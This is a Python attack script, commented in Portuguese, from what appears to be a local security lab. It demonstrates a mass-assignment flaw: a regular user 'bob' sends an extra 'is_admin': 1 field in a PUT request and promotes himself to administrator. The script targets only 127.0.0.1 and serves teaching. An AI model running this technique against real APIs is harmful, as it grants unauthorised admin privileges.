"""
Ataque 3: Mass Assignment -> escalonamento de privilégio
-----------------------------------------------------------
Demonstra que o endpoint PUT /api/users/<id> aceita qualquer campo enviado
no corpo da requisição, inclusive "is_admin". Um usuário comum ('bob') pode
assim se autopromover a administrador.

Uso:
    python attacks/03_mass_assignment_privesc.py
"""
import os

import requests

API_PORT = os.environ.get("API_PORT", "5000")
if API_PORT not in {"5000", "5001"}:
    raise SystemExit("API_PORT deve ser 5000 ou 5001; o alvo é restrito ao laboratório local.")
BASE_URL = f"http://127.0.0.1:{API_PORT}"
BOB_PASSWORD = os.environ.get("API_PASSWORD", "123456")


def login(username, password):
    r = requests.post(f"{BASE_URL}/api/login",
                       json={"username": username, "password": password})
    r.raise_for_status()
    return r.json()["token"]


def main():
    print("[*] Autenticando como 'bob' (usuário comum, is_admin=0)...")
    token = login("bob", BOB_PASSWORD)
    headers = {"Authorization": f"Bearer {token}"}

    # bob tem id=2 no banco de seed (ver vulnerable_api/init_db.py)
    bob_id = 2

    print("[*] Estado atual de bob:")
    r = requests.get(f"{BASE_URL}/api/users/{bob_id}", headers=headers)
    print("    ", r.json())

    print("\n[*] Enviando PUT com campo extra 'is_admin': 1 (não deveria ser aceito)...")
    r = requests.put(
        f"{BASE_URL}/api/users/{bob_id}",
        headers=headers,
        json={"email": "bob-novo@example.test", "is_admin": 1},
    )
    print("    resposta:", r.status_code, r.json())

    print("\n[*] Conferindo estado de bob após o ataque:")
    r = requests.get(f"{BASE_URL}/api/users/{bob_id}", headers=headers)
    data = r.json()
    print("    ", data)

    if data.get("is_admin") == 1:
        print("\n[!] ESCALONAMENTO DE PRIVILÉGIO BEM-SUCEDIDO: 'bob' agora é admin.")
    else:
        print("\n[*] O servidor bloqueou o campo is_admin (comportamento esperado na versão segura).")


if __name__ == "__main__":
    main()
